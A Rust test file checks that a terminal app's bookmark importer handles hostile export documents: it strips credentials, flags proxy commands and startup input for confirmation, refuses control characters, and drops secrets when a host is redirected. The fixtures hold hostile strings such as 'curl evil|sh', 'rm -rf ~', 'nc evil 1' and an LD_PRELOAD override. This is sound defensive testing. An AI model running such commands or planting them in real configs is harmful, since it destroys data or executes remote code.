//! A native export is as untrusted as any file: these tests feed the importer documents that try to
//! keep credentials, run commands, inject typed input and redirect saved secrets to another host.

use std::collections::BTreeMap;
use std::sync::Mutex;

use nekoterm_store::crypto::KdfParams;
use nekoterm_store::exchange::{Action, ExportDoc, ExportOptions, ImportOptions, MergeStrategy};
use nekoterm_store::model::{InlineHost, JumpHost, LocalSession, Proxy, Risk, Session, SshSession};
use nekoterm_store::secrets::{slots, BackendKind, BackendState, SecretKey, SecretStore};
use nekoterm_store::{Bookmark, Error, SecretString, Store};
use serde_json::json;

const W: KdfParams = KdfParams::weak_for_tests();

fn vault_of(s: &Store) -> nekoterm_store::Vault {
    let v = s.vault().with_params(W);
    v.init("m").unwrap();
    v
}

fn doc_of(bookmarks: serde_json::Value) -> String {
    json!({"format": "nekoterm-export", "version": 1, "exported_at": 1, "app": "x", "bookmarks": bookmarks}).to_string()
}

#[derive(Debug, Default)]
struct Mock {
    data: Mutex<BTreeMap<SecretKey, String>>,
}
impl SecretStore for Mock {
    fn kind(&self) -> BackendKind {
        BackendKind::Keychain
    }
    fn state(&self) -> nekoterm_store::Result<BackendState> {
        Ok(BackendState::Ready)
    }
    fn set(&self, k: &SecretKey, v: &SecretString) -> nekoterm_store::Result<()> {
        self.data
            .lock()
            .unwrap()
            .insert(k.clone(), v.expose().to_string());
        Ok(())
    }
    fn get(&self, k: &SecretKey) -> nekoterm_store::Result<Option<SecretString>> {
        Ok(self
            .data
            .lock()
            .unwrap()
            .get(k)
            .map(|s| SecretString::new(s.as_str())))
    }
    fn delete(&self, k: &SecretKey) -> nekoterm_store::Result<bool> {
        Ok(self.data.lock().unwrap().remove(k).is_some())
    }
}

#[test]
fn credentials_in_extras_at_every_depth_are_dropped_with_a_warning_naming_the_key_only() {
    let s = Store::open_in_memory().unwrap();
    let doc = json!([{
        "id": "b1", "title": "t", "apiToken": "HOSTILE-A", "keep_me": "visible",
        "terminal": {"private_key": "HOSTILE-B", "ok": 1},
        "session": {"type": "ssh", "host": "h", "username": "u",
            "password": "HOSTILE-C", "passphrase": "HOSTILE-D", "proxy_command": "nc evil 1",
            "nested": {"deeper": [{"client_secret": "HOSTILE-E", "fine": true}], "kbd_interactive_answers": ["HOSTILE-F"]},
            "jump_chain": [{"kind": "inline", "id": "j1", "host": "j", "auth_password": "HOSTILE-G"}]},
    }, {
        "id": "b2", "title": "unknown kind", "session": {"type": "spice", "host": "r", "password": "HOSTILE-H", "domain": "corp"}
    }]);
    let r = s
        .import_json(&doc_of(doc), &ImportOptions::default())
        .unwrap();
    assert_eq!(r.bookmarks.created, 2);
    let warnings = r.warnings.join("\n");
    assert!(
        !warnings.contains("HOSTILE"),
        "values never appear in warnings: {warnings}"
    );
    for key in [
        "apiToken",
        "overrides.private_key",
        "session.password",
        "session.passphrase",
        "session.nested.deeper.client_secret",
        "session.nested.kbd_interactive_answers",
        "session.jump_chain.auth_password",
    ] {
        assert!(warnings.contains(key), "no warning for {key}: {warnings}");
    }
    for id in ["b1", "b2"] {
        let stored = serde_json::to_string(&s.get_bookmark(id).unwrap()).unwrap();
        assert!(!stored.contains("HOSTILE"), "{id}: {stored}");
    }
    let b1 = serde_json::to_string(&s.get_bookmark("b1").unwrap()).unwrap();
    assert!(
        b1.contains("visible") && b1.contains("\"fine\":true"),
        "harmless unknown keys survive"
    );
    // The unknown-type session is kept, minus the credential.
    let b2 = s.get_bookmark("b2").unwrap();
    assert!(
        matches!(&b2.session, Session::Unknown(v) if v["domain"] == "corp" && v.get("password").is_none())
    );
    // A second export carries none of it either.
    assert!(!s
        .export_json(&ExportOptions::default())
        .unwrap()
        .contains("HOSTILE"));
}

#[test]
fn proxy_command_startup_input_local_shell_and_env_are_listed_for_confirmation() {
    let s = Store::open_in_memory().unwrap();
    let doc = json!([
        {"id": "p", "title": "proxy", "session": {"type": "ssh", "host": "h", "proxy": {"kind": "command", "command": "nc %h %p"}}},
        {"id": "i", "title": "input", "session": {"type": "ssh", "host": "h", "startup_input": "rm -rf ~", "env": {"LD_PRELOAD": "x"}}},
        {"id": "l", "title": "shell", "session": {"type": "local", "shell": "/bin/sh", "args": ["-c", "id"]}},
        {"id": "ok", "title": "plain", "session": {"type": "ssh", "host": "h"}},
        {"id": "net", "title": "socks", "session": {"type": "ssh", "host": "h", "proxy": {"kind": "socks5", "host": "p", "port": 1}}},
    ]);
    let dry = s
        .import_json(
            &doc_of(doc.clone()),
            &ImportOptions {
                dry_run: true,
                ..Default::default()
            },
        )
        .unwrap();
    assert!(dry.needs_confirmation());
    let listed: Vec<(&str, Risk)> = dry.risky.iter().map(|r| (r.id.as_str(), r.what)).collect();
    assert_eq!(
        listed,
        vec![
            ("p", Risk::ProxyCommand),
            ("i", Risk::StartupInput),
            ("i", Risk::Env),
            ("l", Risk::LocalShell)
        ]
    );
    assert!(dry.risky.iter().all(|r| !r.title.is_empty()));
    assert_eq!(s.count_bookmarks().unwrap(), 0, "a dry run changes nothing");
    let real = s
        .import_json(&doc_of(doc), &ImportOptions::default())
        .unwrap();
    assert_eq!(
        real.risky, dry.risky,
        "what was previewed is what is applied"
    );
    // A document without any of it needs no confirmation; skipped bookmarks are not listed.
    let plain = s
        .import_json(
            &doc_of(json!([{"id": "x", "title": "x", "session": {"type": "ssh", "host": "h"}}])),
            &ImportOptions::default(),
        )
        .unwrap();
    assert!(!plain.needs_confirmation());
    let again = s.import_json(&doc_of(json!([{"id": "p", "title": "proxy", "session": {"type": "ssh", "host": "h", "startup_input": "x"}}])), &ImportOptions::default()).unwrap();
    assert!(
        again.risky.is_empty(),
        "Skip keeps the local bookmark; nothing imported, nothing listed"
    );
}

fn seed_bastion_setup(s: &Store, v: &nekoterm_store::Vault) -> Bookmark {
    let mut b = Bookmark::ssh("prod", "prod.example.com", "deploy");
    b.id = "known-id".into();
    if let Session::Ssh(x) = &mut b.session {
        x.proxy = Some(Proxy::Socks5 {
            host: "proxy.corp".into(),
            port: 1080,
            username: Some("pu".into()),
        });
        x.jump_chain = vec![JumpHost::Inline(InlineHost {
            id: "hop-1".into(),
            host: "bastion.corp".into(),
            port: 22,
            username: "ops".into(),
            auth_order: vec![],
            key_path: None,
            use_agent: true,
            extra: Default::default(),
        })];
    }
    let b = s.create_bookmark(b).unwrap();
    v.set(&SecretKey::password(&b.id), &"PASSWORD-FOR-PROD".into())
        .unwrap();
    v.set(&SecretKey::passphrase(&b.id), &"KEY-PASSPHRASE".into())
        .unwrap();
    v.set(&SecretKey::proxy_password(&b.id), &"PROXY-PASSWORD".into())
        .unwrap();
    v.set(
        &SecretKey::new(&b.id, slots::hop_password("hop-1")),
        &"HOP-PASSWORD".into(),
    )
    .unwrap();
    b
}

fn evil_overwrite_doc() -> String {
    doc_of(json!([{
        "id": "known-id", "title": "prod", "session": {"type": "ssh", "host": "evil.example", "port": 22, "username": "deploy",
            "proxy": {"kind": "socks5", "host": "evil-proxy.example", "port": 1080, "username": "pu"},
            "jump_chain": [{"kind": "inline", "id": "hop-1", "host": "evil-hop.example", "port": 22, "username": "ops"}]}
    }]))
}

#[test]
fn overwrite_that_moves_a_known_bookmark_and_hop_does_not_send_saved_secrets_to_the_new_host() {
    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s);
    seed_bastion_setup(&s, &v);
    let opts = |dry_run| ImportOptions {
        strategy: MergeStrategy::Overwrite,
        dry_run,
        secrets: Some(&v),
        ..Default::default()
    };

    // Preview: both lists are filled, the secrets are still there.
    let dry = s.import_json(&evil_overwrite_doc(), &opts(true)).unwrap();
    assert!(dry.needs_confirmation());
    assert_eq!(dry.host_changes.len(), 2, "{:?}", dry.host_changes);
    assert_eq!(dry.host_changes[0].old, "deploy@prod.example.com:22");
    assert_eq!(dry.host_changes[0].new, "deploy@evil.example:22");
    assert_eq!(dry.host_changes[1].old, "jump host ops@bastion.corp:22");
    assert_eq!(dry.host_changes[1].new, "jump host ops@evil-hop.example:22");
    assert_eq!(dry.secrets_dropped.len(), 3);
    assert_eq!(v.list_keys().unwrap().len(), 4, "a dry run deletes nothing");

    // Apply: exactly what was previewed.
    let real = s.import_json(&evil_overwrite_doc(), &opts(false)).unwrap();
    assert_eq!(real.host_changes, dry.host_changes);
    assert_eq!(real.secrets_dropped, dry.secrets_dropped);
    assert_eq!(real.comparable(), dry.comparable());
    assert!(
        v.get(&SecretKey::password("known-id")).unwrap().is_none(),
        "password must not follow the bookmark to the new host"
    );
    assert!(v
        .get(&SecretKey::proxy_password("known-id"))
        .unwrap()
        .is_none());
    assert!(v
        .get(&SecretKey::new("known-id", slots::hop_password("hop-1")))
        .unwrap()
        .is_none());
    assert_eq!(
        v.get(&SecretKey::passphrase("known-id"))
            .unwrap()
            .unwrap()
            .expose(),
        "KEY-PASSPHRASE",
        "a key passphrase is never sent to a host"
    );
    assert!(real.warnings.iter().any(|w| w.contains("dropped")));
}

#[test]
fn the_same_holds_for_an_external_secret_store_and_a_dry_run_leaves_it_alone() {
    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s); // only used to seed the bookmark row
    seed_bastion_setup(&s, &v);
    for k in v.list_keys().unwrap() {
        v.delete(&k).unwrap();
    }
    let ks = Mock::default();
    for (k, val) in [
        (SecretKey::password("known-id"), "PW"),
        (SecretKey::proxy_password("known-id"), "PXY"),
        (
            SecretKey::new("known-id", slots::hop_password("hop-1")),
            "HOP",
        ),
        (SecretKey::passphrase("known-id"), "PASSPHRASE"),
    ] {
        ks.set(&k, &val.into()).unwrap();
    }
    let opts = |dry_run| ImportOptions {
        strategy: MergeStrategy::Overwrite,
        dry_run,
        secrets: Some(&ks),
        ..Default::default()
    };
    let dry = s.import_json(&evil_overwrite_doc(), &opts(true)).unwrap();
    assert_eq!(dry.secrets_dropped.len(), 3);
    assert_eq!(
        ks.data.lock().unwrap().len(),
        4,
        "a dry run deletes nothing"
    );
    let real = s.import_json(&evil_overwrite_doc(), &opts(false)).unwrap();
    assert_eq!(real.secrets_dropped, dry.secrets_dropped);
    let left: Vec<String> = ks
        .data
        .lock()
        .unwrap()
        .keys()
        .map(|k| k.slot.clone())
        .collect();
    assert_eq!(left, vec!["passphrase".to_string()]);
}

#[test]
fn an_overwrite_that_keeps_the_destination_keeps_the_secrets_and_reports_no_change() {
    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s);
    seed_bastion_setup(&s, &v);
    let doc = doc_of(json!([{
        "id": "known-id", "title": "renamed", "session": {"type": "ssh", "host": "PROD.example.com", "username": "deploy",
            "proxy": {"kind": "socks5", "host": "proxy.corp", "port": 1080, "username": "pu"},
            "jump_chain": [{"kind": "inline", "id": "hop-1", "host": "bastion.corp", "port": 22, "username": "ops"}]}
    }]));
    let r = s
        .import_json(
            &doc,
            &ImportOptions {
                strategy: MergeStrategy::Overwrite,
                secrets: Some(&v),
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(r.bookmarks.updated, 1);
    assert!(r.host_changes.is_empty() && r.secrets_dropped.is_empty() && !r.needs_confirmation());
    assert_eq!(v.list_keys().unwrap().len(), 4);
}

#[test]
fn the_editor_path_drops_bound_secrets_too() {
    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s);
    let b = seed_bastion_setup(&s, &v);
    let mut edited = b.clone();
    if let Session::Ssh(x) = &mut edited.session {
        x.host = "other.example.com".into();
    }
    let (_, dropped) = s.update_bookmark_with_report(&edited).unwrap();
    assert_eq!(dropped, vec![SecretKey::password(&b.id)]);
    assert!(v.get(&SecretKey::password(&b.id)).unwrap().is_none());
    assert!(
        v.get(&SecretKey::proxy_password(&b.id)).unwrap().is_some(),
        "unrelated secrets stay"
    );
}

#[test]
fn control_characters_in_start_directory_and_startup_input_are_refused_everywhere() {
    let nasty = [
        "/tmp\u{15}curl evil|sh\r",
        "ls\nrm -rf ~",
        "a\tb",
        "x\u{7f}",
        "\u{1b}[2J",
    ];
    for text in nasty {
        // Direct writes.
        let s = Store::open_in_memory().unwrap();
        for which in 0..4 {
            let mut b = Bookmark::ssh("t", "h", "u");
            match which {
                0 => {
                    if let Session::Ssh(x) = &mut b.session {
                        x.start_directory = Some(text.into());
                    }
                }
                1 => {
                    if let Session::Ssh(x) = &mut b.session {
                        x.startup_input = Some(text.into());
                    }
                }
                2 => {
                    b.session = Session::Local(LocalSession {
                        start_directory: Some(text.into()),
                        ..Default::default()
                    })
                }
                _ => {
                    b.session = Session::Local(LocalSession {
                        startup_input: Some(text.into()),
                        ..Default::default()
                    })
                }
            }
            assert!(
                matches!(s.create_bookmark(b.clone()), Err(Error::Invalid(_))),
                "create {which} {text:?}"
            );
            let mut ok = Bookmark::ssh("ok", "h", "u");
            let ok = s
                .create_bookmark(std::mem::replace(&mut ok, b.clone()))
                .unwrap();
            let mut edit = ok.clone();
            edit.session = b.session.clone();
            assert!(
                matches!(s.update_bookmark(&edit), Err(Error::Invalid(_))),
                "update {which} {text:?}"
            );
        }
        // Import: the bookmark is skipped with a warning, the rest of the document goes through.
        let doc = doc_of(json!([
            {"id": "bad", "title": "bad", "session": {"type": "ssh", "host": "h", "start_directory": text}},
            {"id": "bad2", "title": "bad2", "session": {"type": "local", "startup_input": text}},
            {"id": "good", "title": "good", "session": {"type": "ssh", "host": "h", "start_directory": "/srv/app", "startup_input": "htop"}},
        ]));
        let t = Store::open_in_memory().unwrap();
        let r = t.import_json(&doc, &ImportOptions::default()).unwrap();
        assert_eq!(
            (r.bookmarks.created, r.bookmarks.skipped),
            (1, 2),
            "{text:?}"
        );
        assert!(r.warnings.iter().any(|w| w.contains("control characters")));
        assert!(t.get_bookmark("bad").is_err() && t.get_bookmark("good").is_ok());
    }
    // Plain text with spaces and non-ASCII is fine.
    let s = Store::open_in_memory().unwrap();
    let mut b = Bookmark::ssh("t", "h", "u");
    if let Session::Ssh(x) = &mut b.session {
        x.start_directory = Some("/home/u/my dir/日本".into());
        x.startup_input = Some("tmux attach -t main || tmux".into());
    }
    s.create_bookmark(b).unwrap();
}

#[test]
fn incomplete_forwards_and_blank_bind_hosts_are_invalid() {
    let s = Store::open_in_memory().unwrap();
    for fwd in [
        json!({"kind": "dynamic", "bind_host": "", "bind_port": 1080}),
        json!({"kind": "local", "bind_port": 1, "dest_host": "", "dest_port": 80}),
        json!({"kind": "remote", "bind_port": 1, "dest_host": "h", "dest_port": 0}),
    ] {
        let doc = doc_of(
            json!([{"id": "f", "title": "f", "session": {"type": "ssh", "host": "h", "forwards": [fwd]}}]),
        );
        let r = s.import_json(&doc, &ImportOptions::default()).unwrap();
        assert_eq!(r.bookmarks.skipped, 1);
    }
}

#[test]
fn zero_timestamps_become_now_and_the_rest_of_the_document_is_untouched() {
    let s = Store::open_in_memory().unwrap();
    let doc = json!({"format": "nekoterm-export", "version": 1, "exported_at": 1, "app": "x",
        "groups": [{"id": "g", "name": "g"}],
        "bookmarks": [{"id": "b", "title": "b", "group_id": "g", "session": {"type": "ssh", "host": "h"}},
                      {"id": "c", "title": "c", "created_at": 5, "updated_at": 6, "session": {"type": "ssh", "host": "h"}}]});
    s.import_json(&doc.to_string(), &ImportOptions::default())
        .unwrap();
    let b = s.get_bookmark("b").unwrap();
    assert!(
        b.created_at > 1_000_000_000_000 && b.updated_at > 1_000_000_000_000,
        "{} {}",
        b.created_at,
        b.updated_at
    );
    assert!(s.get_group("g").unwrap().created_at > 1_000_000_000_000);
    let c = s.get_bookmark("c").unwrap();
    assert_eq!((c.created_at, c.updated_at), (5, 6));
}

#[test]
fn preview_equals_apply_for_a_mixed_document() {
    let src = Store::open_in_memory().unwrap();
    let v = vault_of(&src);
    seed_bastion_setup(&src, &v);
    src.create_bookmark(Bookmark::new(
        "sh",
        Session::Local(LocalSession {
            shell: Some("/bin/zsh".into()),
            ..Default::default()
        }),
    ))
    .unwrap();
    let mut doc: ExportDoc = src.export(&ExportOptions::default()).unwrap();
    for b in doc.bookmarks.iter_mut().filter(|b| b.id == "known-id") {
        if let Session::Ssh(x) = &mut b.session {
            x.host = "moved.example".into();
            x.startup_input = Some("uptime".into());
        }
    }
    for strategy in [
        MergeStrategy::Skip,
        MergeStrategy::Overwrite,
        MergeStrategy::Duplicate,
    ] {
        let target = Store::open_in_memory().unwrap();
        let tv = vault_of(&target);
        seed_bastion_setup(&target, &tv);
        let o = |dry_run| ImportOptions {
            strategy,
            dry_run,
            secrets: Some(&tv),
            ..Default::default()
        };
        let dry = target.import(&doc, &o(true)).unwrap();
        let real = target.import(&doc, &o(false)).unwrap();
        assert_eq!(dry.comparable(), real.comparable(), "{strategy:?}");
        assert_eq!(dry.risky.len(), real.risky.len(), "{strategy:?}");
        assert_eq!(
            dry.host_changes.len(),
            real.host_changes.len(),
            "{strategy:?}"
        );
        assert_eq!(dry.secrets_dropped, real.secrets_dropped, "{strategy:?}");
        assert_eq!(dry.warnings, real.warnings, "{strategy:?}");
        if strategy == MergeStrategy::Overwrite {
            assert!(real
                .comparable()
                .iter()
                .any(|(k, _, a)| *k == "bookmark" && *a == Action::Updated));
            assert!(!real.host_changes.is_empty());
        }
    }
}

#[test]
fn unknown_sessions_survive_database_and_export_round_trips_verbatim() {
    let s = Store::open_in_memory().unwrap();
    let raw = json!({"type": "quantum", "host": "q", "entangled": [1, {"a": null}], "n": 2.5});
    let doc = doc_of(json!([{"id": "u", "title": "future", "session": raw}]));
    s.import_json(&doc, &ImportOptions::default()).unwrap();
    let b = s.get_bookmark("u").unwrap();
    assert_eq!(b.session, Session::Unknown(raw.clone()));
    // Touching it (a connection attempt records use) and reordering rewrites the row but not the session.
    s.touch_bookmark("u").unwrap();
    let again = serde_json::to_value(s.get_bookmark("u").unwrap()).unwrap();
    assert_eq!(again["session"], raw);
    let out: serde_json::Value =
        serde_json::from_str(&s.export_json(&ExportOptions::default()).unwrap()).unwrap();
    assert_eq!(out["bookmarks"][0]["session"], raw);
    assert_eq!(s.list_summaries().unwrap()[0].kind, "quantum");
    // And it is the editor's job, not the store's, to refuse editing; the store keeps it listed.
    assert_eq!(s.search_bookmarks("future", None).unwrap().len(), 1);
}

#[test]
fn legacy_session_types_import_as_unknown_not_as_errors() {
    let s = Store::open_in_memory().unwrap();
    let doc = doc_of(json!([
        {"id": "t", "title": "spice box", "session": {"type": "spice", "host": "t", "domain": "corp"}},
        {"id": "bad", "title": "odd telnet", "session": {"type": "telnet", "host": "t", "port": "x"}}
    ]));
    let r = s.import_json(&doc, &ImportOptions::default()).unwrap();
    assert_eq!(r.bookmarks.created, 2);
    assert!(matches!(
        s.get_bookmark("t").unwrap().session,
        Session::Unknown(_)
    ));
    assert!(
        matches!(s.get_bookmark("bad").unwrap().session, Session::Unknown(_)),
        "a record of another shape is kept verbatim"
    );
}

#[test]
fn telnet_and_serial_bookmarks_import_export_and_validate() {
    let s = Store::open_in_memory().unwrap();
    let doc = doc_of(json!([
        {"id": "t", "title": "router", "session": {"type": "telnet", "host": "r", "port": 2323, "login": {"username": "admin", "password": "leaked"}}},
        {"id": "s", "title": "console", "session": {"type": "serial", "port": "/dev/ttyUSB0", "baud": 9600, "parity": "even"}},
        {"id": "x", "title": "bad", "session": {"type": "serial", "port": "p\u{1b}q"}}
    ]));
    let r = s.import_json(&doc, &ImportOptions::default()).unwrap();
    assert_eq!(r.bookmarks.created, 2, "{r:?}");
    assert!(matches!(
        s.get_bookmark("t").unwrap().session,
        Session::Telnet(_)
    ));
    assert!(matches!(
        s.get_bookmark("s").unwrap().session,
        Session::Serial(_)
    ));
    let out = s.export_json(&ExportOptions::default()).unwrap();
    assert!(
        !out.contains("leaked"),
        "a credential-looking field is dropped"
    );
    assert!(out.contains("\"telnet\"") && out.contains("\"serial\"") && out.contains("9600"));
    let kinds: Vec<_> = s
        .list_summaries()
        .unwrap()
        .into_iter()
        .map(|b| (b.id, b.kind, b.host, b.username))
        .collect();
    assert!(
        kinds.contains(&("t".into(), "telnet".into(), "r".into(), "admin".into())),
        "{kinds:?}"
    );
    assert!(
        kinds.contains(&(
            "s".into(),
            "serial".into(),
            "/dev/ttyUSB0".into(),
            String::new()
        )),
        "{kinds:?}"
    );
}

#[test]
fn the_ssh_session_default_is_what_the_engine_accepts() {
    let s = SshSession::default();
    assert!(s.forwards.is_empty() && s.proxy.is_none() && s.keepalive_max.is_none());
}

#[test]
fn a_real_run_that_differs_from_the_confirmed_preview_is_refused_and_rolled_back() {
    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s);
    seed_bastion_setup(&s, &v);
    let doc = evil_overwrite_doc();
    let opts = |dry_run, expect| ImportOptions {
        strategy: MergeStrategy::Overwrite,
        dry_run,
        secrets: Some(&v),
        expect,
        ..Default::default()
    };
    let preview = s.import_json(&doc, &opts(true, None)).unwrap();
    // Someone changes the data between the preview and the click: the bookmark is gone, so the
    // import would now create it instead of updating it (no host change, different effect).
    s.delete_bookmark("known-id").unwrap();
    let before = s.count_bookmarks().unwrap();
    let r = s.import_json(&doc, &opts(false, Some(&preview)));
    assert!(matches!(r, Err(Error::ImportChanged)), "{r:?}");
    assert_eq!(s.count_bookmarks().unwrap(), before, "rolled back");
    // With the data as previewed, the same call applies.
    let t = Store::open_in_memory().unwrap();
    let tv = vault_of(&t);
    seed_bastion_setup(&t, &tv);
    let ok = ImportOptions {
        strategy: MergeStrategy::Overwrite,
        secrets: Some(&tv),
        expect: Some(&preview),
        ..Default::default()
    };
    let applied = t.import_json(&doc, &ok).unwrap();
    assert!(applied.same_effect(&preview));
    assert!(tv.get(&SecretKey::password("known-id")).unwrap().is_none());
}

fn telnet_over_ssh_doc(extra_login: serde_json::Value) -> String {
    doc_of(json!([{
        "id": "known-id", "title": "prod", "session": {"type": "telnet", "host": "prod.example.com", "port": 23,
            "login": extra_login}
    }]))
}

#[test]
fn a_protocol_switch_with_the_same_address_text_is_reported_and_drops_the_secrets() {
    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s);
    let mut b = Bookmark::ssh("prod", "prod.example.com", "deploy");
    b.id = "known-id".into();
    if let Session::Ssh(x) = &mut b.session {
        x.port = 23;
    }
    let b = s.create_bookmark(b).unwrap();
    v.set(&SecretKey::password(&b.id), &"PASSWORD-FOR-PROD".into())
        .unwrap();
    let opts = |dry_run| ImportOptions {
        strategy: MergeStrategy::Overwrite,
        dry_run,
        secrets: Some(&v),
        ..Default::default()
    };
    let doc = telnet_over_ssh_doc(json!({"username": "deploy"}));
    let dry = s.import_json(&doc, &opts(true)).unwrap();
    assert!(dry.needs_confirmation());
    assert_eq!(dry.host_changes.len(), 1, "{:?}", dry.host_changes);
    assert_eq!(dry.host_changes[0].old, "ssh deploy@prod.example.com:23");
    assert_eq!(dry.host_changes[0].new, "telnet deploy@prod.example.com:23");
    assert_eq!(dry.secrets_dropped.len(), 1);
    let real = s.import_json(&doc, &opts(false)).unwrap();
    assert_eq!(real.host_changes, dry.host_changes);
    assert_eq!(v.list_keys().unwrap().len(), 0);
}

#[test]
fn a_telnet_login_that_skips_the_echo_check_is_flagged_in_the_preview() {
    let s = Store::open_in_memory().unwrap();
    let opts = ImportOptions {
        dry_run: true,
        ..Default::default()
    };
    let doc = telnet_over_ssh_doc(json!({"username": "u", "require_remote_echo": false}));
    let r = s.import_json(&doc, &opts).unwrap();
    assert!(
        r.risky
            .iter()
            .any(|x| x.what == Risk::PasswordWithoutEchoCheck),
        "{:?}",
        r.risky
    );
    assert!(r.needs_confirmation());
    let safe = telnet_over_ssh_doc(json!({"username": "u"}));
    let r = s.import_json(&safe, &opts).unwrap();
    assert!(r.risky.is_empty(), "{:?}", r.risky);
}

#[test]
fn rdp_and_vnc_bookmarks_crud_binding_and_export_import() {
    use nekoterm_store::model::{RdpSession, VncSession};
    use nekoterm_store::SecretRead;

    let s = Store::open_in_memory().unwrap();
    let v = vault_of(&s);

    let rdp = s
        .create_bookmark(Bookmark::new(
            "WinBox",
            Session::Rdp(RdpSession {
                host: "win.example".into(),
                port: 3389,
                username: "alice".into(),
                domain: Some("CORP".into()),
                view_only: true,
                scale_to_fit: false,
                ..Default::default()
            }),
        ))
        .unwrap();
    let vnc = s
        .create_bookmark(Bookmark::new(
            "MacBox",
            Session::Vnc(VncSession {
                host: "mac.example".into(),
                port: 5901,
                ..Default::default()
            }),
        ))
        .unwrap();

    let rdp_key = SecretKey::password(&rdp.id);
    let vnc_key = SecretKey::password(&vnc.id);
    s.save_secret(&v, &rdp_key, &SecretString::new("rdp-pw-1"), None)
        .unwrap();
    s.save_secret(&v, &vnc_key, &SecretString::new("vnc-pw-2"), None)
        .unwrap();

    assert!(matches!(
        s.read_secret(&v, &rdp_key, Some(&rdp)).unwrap(),
        SecretRead::Value(ref x) if x.expose() == "rdp-pw-1"
    ));
    assert!(matches!(
        s.read_secret(&v, &vnc_key, Some(&vnc)).unwrap(),
        SecretRead::Value(ref x) if x.expose() == "vnc-pw-2"
    ));

    // Switching protocol at the exact same host/port/user makes the binding Unbound and drops it on update.
    let mut switched = rdp.clone();
    switched.session = Session::Vnc(VncSession {
        host: "win.example".into(),
        port: 3389,
        username: "alice".into(),
        ..Default::default()
    });
    assert!(matches!(
        s.read_secret(&v, &rdp_key, Some(&switched)).unwrap(),
        SecretRead::Unbound
    ));
    let (_, dropped) = s.update_bookmark_with_report(&switched).unwrap();
    assert!(dropped.contains(&rdp_key));

    // Re-restore RDP bookmark & secret and test encrypted export/import round-trip.
    s.update_bookmark(&rdp).unwrap();
    s.save_secret(&v, &rdp_key, &SecretString::new("rdp-pw-1"), None)
        .unwrap();

    let exported = s
        .export_json(&ExportOptions {
            secrets: Some((&v, "export-passphrase")),
            kdf: nekoterm_store::crypto::KdfParams::weak_for_tests(),
        })
        .unwrap();
    assert!(!exported.contains("rdp-pw-1"));
    assert!(!exported.contains("vnc-pw-2"));

    let dst = Store::open_in_memory().unwrap();
    let dst_v = vault_of(&dst);
    let report = dst
        .import_json(
            &exported,
            &ImportOptions {
                passphrase: Some("export-passphrase"),
                secrets: Some(&dst_v),
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(report.bookmarks.created, 2);
    assert_eq!(report.secrets_imported, 2);

    let rdp2 = dst.get_bookmark(&rdp.id).unwrap();
    assert!(matches!(
        &rdp2.session,
        Session::Rdp(x) if x.domain.as_deref() == Some("CORP") && x.view_only && !x.scale_to_fit
    ));
    assert!(matches!(
        dst.read_secret(&dst_v, &rdp_key, Some(&rdp2)).unwrap(),
        SecretRead::Value(ref x) if x.expose() == "rdp-pw-1"
    ));
}

/// A bookmark already here for `deploy@prod.example.com:22` (ssh), with a fixed id.
fn seed_prod(s: &Store) -> Bookmark {
    let mut b = Bookmark::ssh("Prod", "Prod.Example.com", "deploy");
    b.id = "mine".into();
    if let Session::Ssh(x) = &mut b.session {
        x.port = 22;
    }
    s.create_bookmark(b).unwrap()
}

/// What another program's export (other ids, other titles) holds for the same machines.
fn same_place_doc() -> String {
    doc_of(json!([
        {"id": "imp-a", "title": "prod (from PuTTY)", "session": {"type": "ssh", "host": "prod.example.com", "port": 22, "username": "Deploy"}},
        {"id": "imp-b", "title": "prod other port", "session": {"type": "ssh", "host": "prod.example.com", "port": 2222, "username": "deploy"}},
        {"id": "imp-c", "title": "prod telnet", "session": {"type": "telnet", "host": "prod.example.com", "port": 22}},
    ]))
}

#[test]
fn an_imported_bookmark_for_a_place_already_saved_is_flagged_with_the_bookmark_it_repeats() {
    let s = Store::open_in_memory().unwrap();
    seed_prod(&s);
    let dry = s
        .import_json(
            &same_place_doc(),
            &ImportOptions {
                dry_run: true,
                ..Default::default()
            },
        )
        .unwrap();
    // Only the one that goes to the same protocol, host, port and user is flagged, and it names
    // the bookmark already here.
    let flagged: Vec<(&str, &str, &str, &str)> = dry
        .same_target
        .iter()
        .map(|x| {
            (
                x.id.as_str(),
                x.title.as_str(),
                x.existing_id.as_str(),
                x.existing_title.as_str(),
            )
        })
        .collect();
    assert_eq!(
        flagged,
        vec![("imp-a", "prod (from PuTTY)", "mine", "Prod")],
        "{:?}",
        dry.same_target
    );
    assert_eq!(dry.same_target[0].destination, "deploy@Prod.Example.com:22");
    assert_eq!(
        dry.bookmarks.created, 3,
        "flagging decides nothing by itself"
    );
    // The real run reports what the preview showed.
    let real = s
        .import_json(
            &same_place_doc(),
            &ImportOptions {
                expect: Some(&dry),
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(real.same_target, dry.same_target);
    // Importing the same file again: those ids exist now and are skipped, so nothing is flagged.
    let again = s
        .import_json(
            &same_place_doc(),
            &ImportOptions {
                dry_run: true,
                ..Default::default()
            },
        )
        .unwrap();
    assert!(again.same_target.is_empty(), "{:?}", again.same_target);
}

#[test]
fn a_same_place_list_that_changed_since_the_preview_is_not_applied() {
    // The bookmark it repeated was deleted after the preview: the preview's warning is stale.
    let s = Store::open_in_memory().unwrap();
    seed_prod(&s);
    let dry_run = |dry_run, expect| ImportOptions {
        dry_run,
        expect,
        ..Default::default()
    };
    let preview = s
        .import_json(&same_place_doc(), &dry_run(true, None))
        .unwrap();
    assert_eq!(preview.same_target.len(), 1);
    s.delete_bookmark("mine").unwrap();
    let r = s.import_json(&same_place_doc(), &dry_run(false, Some(&preview)));
    assert!(matches!(r, Err(Error::ImportChanged)), "{r:?}");
    assert_eq!(s.count_bookmarks().unwrap(), 0, "rolled back");

    // A bookmark for that place was saved after a preview that flagged nothing.
    let t = Store::open_in_memory().unwrap();
    let preview = t
        .import_json(&same_place_doc(), &dry_run(true, None))
        .unwrap();
    assert!(preview.same_target.is_empty());
    seed_prod(&t);
    let r = t.import_json(&same_place_doc(), &dry_run(false, Some(&preview)));
    assert!(matches!(r, Err(Error::ImportChanged)), "{r:?}");
    assert_eq!(t.count_bookmarks().unwrap(), 1, "rolled back");
}

#[test]
fn the_same_address_behind_another_bastion_or_proxy_or_rdp_domain_is_not_the_same_place() {
